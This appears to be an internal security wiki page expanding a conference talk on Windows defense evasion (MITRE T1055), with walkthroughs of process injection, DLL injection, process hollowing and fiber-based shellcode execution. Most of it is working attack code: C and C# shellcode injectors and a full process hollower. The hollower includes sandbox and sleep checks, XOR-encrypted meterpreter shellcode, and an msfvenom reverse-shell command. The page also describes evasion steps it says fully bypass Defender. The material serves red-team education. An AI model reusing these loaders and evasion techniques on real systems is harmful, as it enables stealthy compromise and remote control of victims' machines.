# Defense Evasion 101

- [What is defense evasion?](#DefenseEvasion101-Whatisdefenseevasion?)
- [Process Injection (Mitre ID: T1055)](#DefenseEvasion101-ProcessInjection(MitreID:T1055))
  - [What is Process Injection?](#DefenseEvasion101-WhatisProcessInjection?)
- [DLL Injection](#DefenseEvasion101-DLLInjection)
  - [What is a DLL?](#DefenseEvasion101-WhatisaDLL?)
  - [What is DLL Injection?](#DefenseEvasion101-WhatisDLLInjection?)
    - [DLL Injection Concept](#DefenseEvasion101-DLLInjectionConcept)
- [Process Hollowing](#DefenseEvasion101-ProcessHollowing)
  - [What is Process Hollowing?](#DefenseEvasion101-WhatisProcessHollowing?)
    - [Process Hollowing Concept](#DefenseEvasion101-ProcessHollowingConcept)
- [Shellcode Execution through Fibers](#DefenseEvasion101-ShellcodeExecutionthroughFibers)
- [Credits & Thanks](#DefenseEvasion101-Credits&Thanks)
- [References](#DefenseEvasion101-References)

This wiki page is basically a more in-depth guide of my STAckerCon 4 talk which can be found here: <https://web.microsoftstream.com/video/e2581714-463e-437d-a012-1ddb6f929bb4>.

***This is intended to be a  [101](https://en.wikipedia.org/wiki/101_(slang)) page.***

# What is defense evasion?

Defense Evasion involves techniques used by adversaries to evade detection throughout their operations. Common techniques include manipulating security software by uninstalling and/or disabling security software or obfuscating/encrypting scripts and code. Adversaries also try to leverage trusted processes for abuse while hiding and masquerading their tools and techniques.

# Process Injection (Mitre ID: T1055)

## **What is Process Injection?**

Process Injection is a defense evasion technique used by adversaries to persist, masquerade and obtain privileges in operations. This technique can also be used to disguise operations to make it look legitimate when performing malicious activities. Process Injection allows malicious code to execute within the address space of a process. Once the code is injected into a legitimate process, the adversary can perform certain actions like controlling the underlying operating system if security software does not detect and block the technique. Process Injection can also be used to evade security controls & elevate privileges. Security software & an organisations blue team can often detect network communication from certain processes). This means that for OPSEC considerations, when injecting into processes, the chosen host process behavior should be similar to the behavior of injected tool. Injecting into notepad isn’t a good idea as it doesn’t make HTTP requests. It's also worth mentioning that when performing process injection the user would want to inject into a stable process. This is because if the injected process dies, so does whatever the process is performing (e.g. a reverse shell).

*(Its worth noting that Process Injection is typically heavily monitored as it's been a common technique for a while now).*

The latest Red Canary Threat Detection Report named Process Injection as the #6 most common technique which affected 21.7% of their customers.

Other types of process injection include, but are not limited to: APC Injection, PE (Portable Executable) Injection, Process Doppelgänging and Thread Execution Hijacking.

The code block below is a basic Proof-of-Concept (PoC) taken from  [here](https://www.ired.team) which I have slightly modified.

**Process Injection PoC**

```
#include "Windows.h"
#include "stdio.h"

int main(int argc, char* argv[])
{
	//paste shellcode here
	unsigned char buf[] =
		"\xfc\x48\x83\xe4\xf0\xe8\xcc\ <SNIP>";


	HANDLE processHandle;
	HANDLE remoteThread;
	PVOID remoteBuffer;

	printf("Injecting to PID: %i", atoi(argv[1]));
	processHandle = OpenProcess(PROCESS_ALL_ACCESS, FALSE, DWORD(atoi(argv[1])));
	remoteBuffer = VirtualAllocEx(processHandle, NULL, sizeof buf, (MEM_RESERVE | MEM_COMMIT), PAGE_EXECUTE_READWRITE);
	WriteProcessMemory(processHandle, remoteBuffer, buf, sizeof buf, NULL);
	remoteThread = CreateRemoteThread(processHandle, NULL, 0, (LPTHREAD_START_ROUTINE)remoteBuffer, NULL, 0, NULL);
	CloseHandle(processHandle);

	return 0;
}
```

The screenshot below indicates the line numbers.

![](d875658af54728f50b83d0b083d14e5507534847868524d213118c95b8459069)

The dot points below explain what the above PoC is doing.

- On Line 14, OpenProcess is a function used to get a handle on a process
- On Line 15, VirtualAllocEx is a function used to allocate a section of memory within the virtual address space of a specified process (make it readable, writable & executable)
- On Line 16, WriteProcessMemory is used to Write data to an area of memory in a specified process
- On Line 17, CreateRemoteThread is a function used to create a new thread of execution to begin in the address space of the specified process
- And finally, on line 18, specifically, CloseHandle is used to close the handle to the program

**Glossary terms**:

- A thread is a single task that can run concurrently to other threads and can share data. For example, you may have two threads in a program. One thread monitors processes and the other runs shellcode. When your program starts, it creates a thread for the entry point of your program, usually a Main function. So, you can think of a "program" as being made up of threads.
- A handle is a method of establishing communication between processes/files/etc. It allows us to view things like its PID, its name, where its stored, its associated child processes and what DLLs are loaded and so on.

Below is a video to demonstrate the code above. *(Please click the box to make the video appear)*

![](98a043a42976fc0fdfb40d144dce9db5d0c8f2fac910c7383b9eccaabb12c1ca)

1. First a multi/handler is created with a basic TCP payload
2. Secondly, msfvenom is used to create C# shellcode and outputted to a file.
3. We then copy the contents of output.txt to our clipboard using xclip
4. 4 The shellcode is put inside the process injection PoC and we compile the code.
5. Once compiled, notepad.exe is launched and we view notepad in Process Hacker. We can see in the Network tab notepad is not present at all
6. We obtain the process ID of notepad using a PowerShell command, however, in hindsight we can just use Process Hacker or Task Manager to obtain the same output
7. We execute our injector executable and specify notepad’s PID. The tool outputs a message that it injected to the give PID
8. In Process Hacker we can then see that notepad now appears in the network tab and has a remote address & port assigned to it
9. If we navigate back to our Kali Linux machine, we obtain a reverse meterpreter shell

# DLL Injection

DLL Injection is a sub-technique of Process Injection

## **What is a DLL?**

“A DLL (Dynamic-Link Libraries) is a library that contains code and data that can be used by more than one program at the same time. For example, in Windows operating systems, the Comdlg32 DLL performs common dialog box related functions. Each program can use the functionality that is contained in this DLL to implement an Open dialog box. DLLs helps promote code reuse and efficient memory usage.” – Microsoft

## **What is DLL Injection?**

DLL Injection involves injecting DLLs into processes (it has the potential to perform privilege escalation). With DLL Injection you are essentially executing arbitrary code in the address space of a separate live process. It is commonly performed by writing the path to a DLL in the virtual address space of a target process before loading the DLL by invoking a new thread. DLL Injection may evade from security products since the execution is masked by a legit process.

Other types of DLL injection include, but are not limited to: Reflective DLL Injection, and DLL Injection via a Custom .NET Garbage Collector.

Below is a basic Proof-of-Concept (PoC) taken from  [here](https://www.ired.team/offensive-security/code-injection-process-injection/dll-injection) which I have slightly modified.

**DLL Injection PoC**

```
#include <stdio.h>
#include <windows.h>


int main(int argc, char* argv[]) {
	HANDLE processHandle;
	PVOID remoteBuffer;
	// replace below path to the DLL location
	wchar_t dllPath[] = TEXT("C:\\Users\\IEUser\\Desktop\\met.dll");

	printf("Injecting DLL to PID: %i\n", atoi(argv[1]));
	processHandle = OpenProcess(PROCESS_ALL_ACCESS, FALSE, DWORD(atoi(argv[1])));
	remoteBuffer = VirtualAllocEx(processHandle, NULL, sizeof dllPath, MEM_COMMIT, PAGE_READWRITE);
	WriteProcessMemory(processHandle, remoteBuffer, (LPVOID)dllPath, sizeof dllPath, NULL);
	PTHREAD_START_ROUTINE threatStartRoutineAddress = (PTHREAD_START_ROUTINE)GetProcAddress(GetModuleHandle(TEXT("Kernel32")), "LoadLibraryW");
	CreateRemoteThread(processHandle, NULL, 0, threatStartRoutineAddress, remoteBuffer, 0, NULL);
	CloseHandle(processHandle);

	return 0;
}
```

Below is a video to demonstrate the code above. *(Please click the box to make the video appear)*

![](8b88324bb1b96a75e9fced0d344f87737942075391e0dea796e0a9becd9d2048)

1. First a multi/handler is created with a basic TCP payload
2. Secondly, msfvenom is used to create a malicious DLL and its outputted to a file
3. We then setup a python3 HTTP server and we obtain the DLL from the remote machine using wget. We check that the file is on our local system, and we execute mspaint
4. We obtain the PID of mspaint using a powershell command
5. We execute our DLL Injector tool and specify the PID of MSPaint. The tool outputs a message that it injected to the give PID
6. In Process Hacker we check that rundll32 is running as a child process under mspaint. In Process Hacker we can then see that mspaint now appears in the network tab and has a remote address & port assigned to it.
7. If we navigate back to our Kali Linux machine, we obtain a reverse meterpreter shell

(Loading a DLL means calling LoadLibrary from EXE, which attempts to initialize the DLL in the current process (RunDLL32.EXE).

### **DLL Injection Concept**

The below shows malware called Rebhip performing the DLL Injection technique. The following is an explanation of what the malware is doing.

The malware firstly begins by calling VirtualAllocEx to have a space to write the path to its DLL. Then the malware calls WriteProcessMemory to write the path in the allocated memory. Finally, to have the code executed in another process, the malware calls APIs such as CreateRemoteThread. The overall idea is to pass the address of LoadLibrary to the API so that a remote process has to execute the DLL on behalf of the malware.

![](26c3f6638f21b4767fee1a6e70c0a533141d447e03a106009daad8a50d08ec90)

![](aef8a6e8498ca12278a482d09477b7a53702c8cff8ff2206adb638d8599932b4)

# Process Hollowing

## **What is Process Hollowing?**

Process Hollowing (sometimes referred to as *Dynamic Forking*) involves Injecting code into a suspended and hollowed process to attempt to evade process-based defenses. It’s a method of executing arbitrary code in the address space of a separate live process. Process hollowing is typically performed by creating a process in a suspended state then unmapping/hollowing its memory, which can then be substituted with malicious code such as a reverse shell. It’s unlikely to perform privilege escalation due to the injected process inherits the security context of the injecting process, however, this technique may evade from security products since the execution is masked by a legit process similarly to the DLL Injection technique.

Below is a Proof-of-Concept (PoC) taken from  [here](https://ppn.snovvcrash.rocks/red-team/maldev/code-injection/process-hollowing).

**Process Hollowing PoC**

```
using System;
using System.Runtime.InteropServices;

namespace ProcessHollower
{
    class Program
    {
        public const uint CREATE_SUSPENDED = 0x4;
        public const int ProcessBasicInformation = 0;

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Ansi)]
        struct STARTUPINFO
        {
            public Int32 cb;
            public IntPtr lpReserved;
            public IntPtr lpDesktop;
            public IntPtr lpTitle;
            public Int32 dwX;
            public Int32 dwY;
            public Int32 dwXSize;
            public Int32 dwYSize;
            public Int32 dwXCountChars;
            public Int32 dwYCountChars;
            public Int32 dwFillAttribute;
            public Int32 dwFlags;
            public Int16 wShowWindow;
            public Int16 cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput;
            public IntPtr hStdOutput;
            public IntPtr hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        internal struct PROCESS_INFORMATION
        {
            public IntPtr hProcess;
            public IntPtr hThread;
            public int dwProcessId;
            public int dwThreadId;
        }

        [StructLayout(LayoutKind.Sequential)]
        internal struct PROCESS_BASIC_INFORMATION
        {
            public IntPtr Reserved1;
            public IntPtr PebAddress;
            public IntPtr Reserved2;
            public IntPtr Reserved3;
            public IntPtr UniquePid;
            public IntPtr MoreReserved;
        }

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
        static extern bool CreateProcess(string lpApplicationName, string lpCommandLine, IntPtr lpProcessAttributes, IntPtr lpThreadAttributes, bool bInheritHandles, uint dwCreationFlags, IntPtr lpEnvironment, string lpCurrentDirectory, [In] ref STARTUPINFO lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

        [DllImport("ntdll.dll", CallingConvention = CallingConvention.StdCall)]
        private static extern int ZwQueryInformationProcess(IntPtr hProcess, int procInformationClass, ref PROCESS_BASIC_INFORMATION procInformation, uint ProcInfoLen, ref uint retlen);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, [Out] byte[] lpBuffer, int dwSize, out IntPtr lpNumberOfBytesRead);

        [DllImport("kernel32.dll")]
        static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, Int32 nSize, out IntPtr lpNumberOfBytesWritten);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern uint ResumeThread(IntPtr hThread);

        [DllImport("kernel32.dll")]
        static extern void Sleep(uint dwMilliseconds);

        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr VirtualAllocExNuma(IntPtr hProcess, IntPtr lpAddress, uint dwSize, UInt32 flAllocationType, UInt32 flProtect, UInt32 nndPreferred);

        [DllImport("kernel32.dll")]
        static extern IntPtr GetCurrentProcess();

        static void Main(string[] args)
        {
            // Check if we're in a sandbox by calling a rare-emulated API
            if (VirtualAllocExNuma(GetCurrentProcess(), IntPtr.Zero, 0x1000, 0x3000, 0x4, 0) == IntPtr.Zero)
            {
                return;
            }

            // Sleep to evade in-memory scan + check if the emulator did not fast-forward through the sleep instruction
            var rand = new Random();
            uint dream = (uint)rand.Next(10000, 20000);
            double delta = dream / 1000 - 0.5;
            DateTime before = DateTime.Now;
            Sleep(dream);
            if (DateTime.Now.Subtract(before).TotalSeconds < delta)
            {
                Console.WriteLine("Charles, get the rifle out!");
                return;
            }

            // msfvenom -p windows/x64/meterpreter/reverse_https LHOST=192.168.33.128 LPORT=443 -f csharp --encrypt xor --encrypt-key a
            byte[] buf = new byte[510] {0x9d,0x29,0xe2,0x85,0x91,0x89 <SNIP> };

            // XOR-decrypt the shellcode
            for (int i = 0; i < buf.Length; i++)
            {
                buf[i] = (byte)(buf[i] ^ (byte)'a');
            }

            // Create the target process (e.g., svchost.exe) in a suspended state
            STARTUPINFO si = new STARTUPINFO();
            PROCESS_INFORMATION pi = new PROCESS_INFORMATION();
            bool res = CreateProcess(null, "C:\\Windows\\System32\\svchost.exe", IntPtr.Zero, IntPtr.Zero, false, CREATE_SUSPENDED, IntPtr.Zero, null, ref si, out pi);

            // Query created process to extract its base address pointer from PEB (Process Environment Block)
            PROCESS_BASIC_INFORMATION bi = new PROCESS_BASIC_INFORMATION();
            uint tmp = 0;
            IntPtr hProcess = pi.hProcess;
            ZwQueryInformationProcess(hProcess, ProcessBasicInformation, ref bi, (uint)(IntPtr.Size * 6), ref tmp);
            // Pointer to the base address of the EXE image: BASE_ADDR_PTR = PEB_ADDR + 0x10
            IntPtr ptrImageBaseAddress = (IntPtr)((Int64)bi.PebAddress + 0x10);

            // Read 8 bytes of memory (IntPtr.Size is 8 bytes for x64) pointed by the image base address pointer (ptrImageBaseAddress) in order to get the actual value of the image base address
            byte[] baseAddressBytes = new byte[IntPtr.Size];
            IntPtr nRead = IntPtr.Zero;
            ReadProcessMemory(hProcess, ptrImageBaseAddress, baseAddressBytes, baseAddressBytes.Length, out nRead);
            // We're got bytes as a result of memory read, then converted them to Int64 and casted to IntPtr
            IntPtr imageBaseAddress = (IntPtr)(BitConverter.ToInt64(baseAddressBytes, 0));

            // Read 200 bytes of the loaded EXE image and parse PE structure to get the EntryPoint address
            byte[] data = new byte[0x200];
            ReadProcessMemory(hProcess, imageBaseAddress, data, data.Length, out nRead);
            // "e_lfanew" field (4 bytes, UInt32; contains the offset for the PE header): e_lfanew = BASE_ADDR + 0x3C
            uint e_lfanew = BitConverter.ToUInt32(data, 0x3C);
            // EntryPoint RVA (Relative Virtual Address) offset: ENTRYPOINT_RVA_OFFSET = e_lfanew + 0x28
            uint entrypointRvaOffset = e_lfanew + 0x28;
            // EntryPoint RVA (4 bytes, UInt32; contains the offset for the executable EntryPoint address): ENTRYPOINT_RVA = BASE_ADDR + ENTRYPOINT_RVA_OFFSET
            uint entrypointRva = BitConverter.ToUInt32(data, (int)entrypointRvaOffset);
            // Absolute address of the executable EntryPoint: ENTRYPOINT_ADDR = BASE_ADDR + ENTRYPOINT_RVA
            IntPtr entrypointAddress = (IntPtr)((UInt64)imageBaseAddress + entrypointRva);

            // Write the shellcode to the EntryPoint address and resume thread execution
            WriteProcessMemory(hProcess, entrypointAddress, buf, buf.Length, out nRead);
            ResumeThread(pi.hThread);
        }
    }
}
```

To explain the above code in the most simple way possible, the following steps should be followed:

1. Firstly, the target process (e.g. `svchost.exe`) is created in a suspended state.
2. The created process is queried to extract it's base address point from the Process Environment Block (PEB).
3. For 64-bit Architecture, 8 bytes of memory is pointed by the image base address pointer to obtain the actual value of the image base address.
4. A total of 0x200 bytes is read of the loaded `.exe`  image and PE structure is parsed to get the EntryPoint address.
5. The shellcode is written to the EntryPoint address and thread execution is resumed.

Below is a video to demonstrate the code above. *(Please click the box to make the video appear)*

![](345eb0a96ab844471f267e27132895a9e6c70aac7ee318e21327b33da2764e9e)

The screenshot below shows the arbitrary code in the address space of a separate live process (`svchost.exe`) in our case.

![](abf9ed4b01666109844f8902bfcefafbe4ee5487d9f93e7c43b453ff717218ce)

### **Process Hollowing Concept**

The below shows malware called Cryak performing process hollowing. The following is an explanation of what the malware is doing.

The malware firstly begins by creating a new process to host the malicious code in a suspended state. This is done by calling the CreateProcess function and setting the Process Creation Flag to CREATE\_SUSPENDED. The primary thread of the new process is created in a suspended state which does not run until the ResumeThread function is called. Next, it swaps out the contents of the legitimate file with a malicious payload. This is done by unmapping the memory of the target process by calling a function called NtUnmapViewOfSection. This API basically releases all memory pointed to by a section. Now that the memory is unmapped, the loader performs VirtualAllocEx to allocate new memory for the malware and uses WriteProcessMemory to write each of the malware’s sections to the target process space. The malware then calls SetThreadContext to point the entry point to a new code section that it has written. At the end, the malware resumes the suspended thread by calling ResumeThread to take the process out of suspended state.

![](44696e2d76531f06a91823a8315eb8babf67651627215dd984fe09c189624e5b)

![](952277041abf907c020d34327b33db94b2c4b40e72c41b5710f6f08e1fb67a26)

# Shellcode Execution through Fibers

The screenshot below is a PoC showcasing process injection using fibers. For further information, please refer to [here](https://www.ired.team/offensive-security/code-injection-process-injection/executing-shellcode-with-createfiber) which is where some of the code was taken from.

![](a508f67a66ba9b2627f54e5170ceb8c8f71005f9d95147d04f927382c4ed6703)

You can see by the images it’s now detected by Defender, however, in September 2022, it was not.

- Line 4 - Is a function to XOR a source array with a key array
- Line 14 - Is the command used to generate the buff3r. It was then put into CyberChef and XOR was performed over it. The key is just “Adrian” XOR'ed with the letter: `a`
- Line 20 - We decrypt our k3y
- Line 22 - We convert a thread to a fiber
- Line 24 - We allocate a RWX (Read, Write & Executable) section for sh3llc0d3
- Line 26 - We decrypt the shellcode
- Line 28 - We write shellcode to that location and then overwrite the copy on the stack with 0’s
- Line 31 – We create a fiber that will execute the shellcode
- Line 33 – We switch to the fiber we just created. (aka scheduling the fiber)

**Glossary terms**:

 A fiber is a method to execute shellcode in a local process. Essentially, it’s a thread that is handled purely in userland. The kernel does not know of the fibers. A fiber is a unit of execution that must be manually scheduled by the application. Fibers run in the context of the threads that schedule them.

Below is a video to demonstrate the code above. *(Please click the box to make the video appear)*

![](691e95d37c83721f70991f5b32702bf197cff10d02ccd9017c9f7bf26d90d010)

1. First I am showing a key pair I create with openssl. I then create a pem file and create a multi/handler in Metasploit with the reverse\_winhttps payload and specify my keys I just created
2. I then create some csharp shellcode using msfvenom
3. Next I put the shellcode in CyberChef and XOR it with the key as Adrian. Next I put the XORed shellcode inside my C++ Process Injector tool and compile the code
4. I then show that anti-virus is turned on and that virus definitions are up-to-date as of 10/12/22
5. I execute my shellcode, get the epoch time and see that source.exe appears in process hacker
6. We switch over to kali and discover we have a meterpreter session. If we execute the shell command we get a shell, but if we run whoami we notice it hangs. This is because defender has detected our PoC as a virus and kills it

To get around the detection, the following screenshhot shows how to get Epoch Time without Function Calls to bypass Defender.

![](d35fa2f5c0e70cf750a6718f21ea0255a93e85d0559c5afda500bd3adf94fa0d)

If using functional calls, it might be picked up by security software. This technique can be abused to evade automated security software. AV/EDR typically skip over, or patch out known sleep or pause methods in order to stop adversaries from delaying execution of malicious code within a process. If successful, we can evade behavioural analysis measures via waiting so long that the sandbox halts and assumes the code is benign. The Epoch time combined with executing powershell instead of `cmd.exe` evades Defender.

Below is a video to demonstrate the code above. *(Please click the box to make the video appear)*

![](c85ee18e5dda6ce371c51214efa9d3edb947a871e174292515285bd4b1af5cbe)

I am going to skip over the payload generation part and start off by building the new code which contains the epoch time mentioned in the previous slide.

1. Once the program is compiled, we execute it and get the current time since epoch expressed in periods & seconds
2. We then switch back to Kali and obtain a reverse meterpreter shell
3. We then spawn `powershell.exe` and view the malicious processes in Process Hacker. Finally, I show how it’s fully bypassed Defender.

# Credits & Thanks

- [Liam O'Shannessy](/display/~loshannessy@cybercx.com) for giving me the opportunity to present at STAckerCon 4,
- [Simon Martin](/display/~smartin@cybercx.com), [Unknown User (msleeman@cybercx.com)](/display/~msleeman@cybercx.com), & some ex-colleagues for getting me into this area of InfoSec and helping me out with concepts/terms,
- Anyone I might have missed. Sorry! :heart:

# References

- <https://www.youtube.com/watch?v=CwglaQRejio>
- <https://www.picussecurity.com/resource/t1055-process-injection-of-the-mitre-attck-framework>
- <https://attack.mitre.org/techniques/T1055/001/>
- <https://attack.mitre.org/techniques/T1055>
- <https://mez0.cc/posts/malware-utilities>
- <https://www.ired.team/offensive-security/defense-evasion>
- <https://learn.microsoft.com/en-us/windows/win32/api/>
- <https://www.ired.team/offensive-security/defense-evasion>
- [http://www.legacyy.xyz/defenseevasion/windows/2022/07/04/abusing-shareduserdata-for-defense-evasion-and-exploitation.html#get-epoch-time-without-function-calls-in-c](http://www.legacyy.xyz/defenseevasion/windows/2022/07/04/abusing-shareduserdata-for-defense-evasion-and-exploitation.html)
- <https://www.youtube.com/watch?v=LIMw4JZohNo>
- <https://redcanary.com/threat-detection-report/techniques/process-injection>
- <https://attack.mitre.org/techniques/T1055/012/>
- <https://www.elastic.co/blog/ten-process-injection-techniques-technical-survey-common-and-trending-process>